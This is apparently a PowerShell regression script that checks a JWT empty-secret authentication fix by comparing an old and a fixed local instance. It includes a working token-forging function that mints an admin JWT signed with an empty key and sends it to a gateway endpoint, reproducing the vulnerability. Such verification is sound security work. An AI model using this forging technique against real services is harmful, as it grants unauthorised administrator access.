$ErrorActionPreference = 'Continue'
$old = 'E:\079\v6.0Alixander\tmp\auth_iso_old'
$oldfe = 'http://127.0.0.1:5281'; $oldgw = 'http://127.0.0.1:5296'
$fixfe = 'http://127.0.0.1:5181'; $fixgw = 'http://127.0.0.1:5196'
$log = "$old\logs\verify_old.log"
function W($m) { $line = "$(Get-Date -Format 'HH:mm:ss') $m"; Write-Output $line; Add-Content -Path $log -Value $line -Encoding utf8 }
function B64Url([byte[]]$b) { [Convert]::ToBase64String($b).TrimEnd('=').Replace('+','-').Replace('/','_') }
function New-Jwt([string]$secret, [string]$sub, [string]$role = 'admin') {
    $hdr = [Text.Encoding]::UTF8.GetBytes('{"alg":"HS256","typ":"JWT"}')
    $pl  = [Text.Encoding]::UTF8.GetBytes((@{ sub = $sub; role = $role } | ConvertTo-Json -Compress))
    $si = (B64Url $hdr) + '.' + (B64Url $pl)
    $hmac = [System.Security.Cryptography.HMACSHA256]::new([byte[]][Text.Encoding]::UTF8.GetBytes($secret))
    return $si + '.' + (B64Url $hmac.ComputeHash([Text.Encoding]::UTF8.GetBytes($si)))
}
function Req([string]$method, [string]$url, [string]$token = $null, [string]$body = $null) {
    $h = @{}; if ($token) { $h['Authorization'] = "Bearer $token" }
    try {
        if ($body) { $r = Invoke-WebRequest -Uri $url -Method $method -Headers $h -ContentType 'application/json' -Body $body -UseBasicParsing -TimeoutSec 20 -SkipHttpErrorCheck }
        else { $r = Invoke-WebRequest -Uri $url -Method $method -Headers $h -UseBasicParsing -TimeoutSec 20 -SkipHttpErrorCheck }
        return [pscustomobject]@{ code = [int]$r.StatusCode; body = [string]$r.Content }
    } catch { return [pscustomobject]@{ code = -1; body = $_.Exception.Message } }
}

W "=== OLD (empty-secret) instance vs FIXED instance ==="
$u = 'victim_' + [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
$r = Req 'POST' "$oldfe/auth/register" $null (@{ username=$u; password='Pr0be!Passw0rd'; email="$u@example.invalid" } | ConvertTo-Json -Compress)
$tok = ($r.body | ConvertFrom-Json).token
W "1) old instance register '$u' -> $($r.code); issued token segments=$($tok.Split('.').Count) (JWT signed with empty key)"

$a = Req 'GET' "$oldfe/auth/me" $tok
W "2) OLD fe/auth/me with old-instance token -> $($a.code)"
$b = Req 'GET' "$fixfe/auth/me" $tok
W "3) FIXED fe/auth/me with the SAME old-secret token -> $($b.code)  $($b.body -replace '\s+',' ')"

$forged = New-Jwt '' 'admin' 'admin'
$c = Req 'GET' "$oldgw/api/mission/status" $forged
W "4) OLD gw/api/mission/status with FORGED empty-secret JWT (sub=admin) -> $($c.code)  <-- vulnerability reproduced"
$d = Req 'GET' "$fixgw/api/mission/status" $forged
W "5) FIXED gw/api/mission/status with the SAME forged JWT -> $($d.code)  $($d.body -replace '\s+',' ')"

$tokFix = (Req 'GET' "$fixfe/auth/config").body | Out-Null
W "=== END ==="
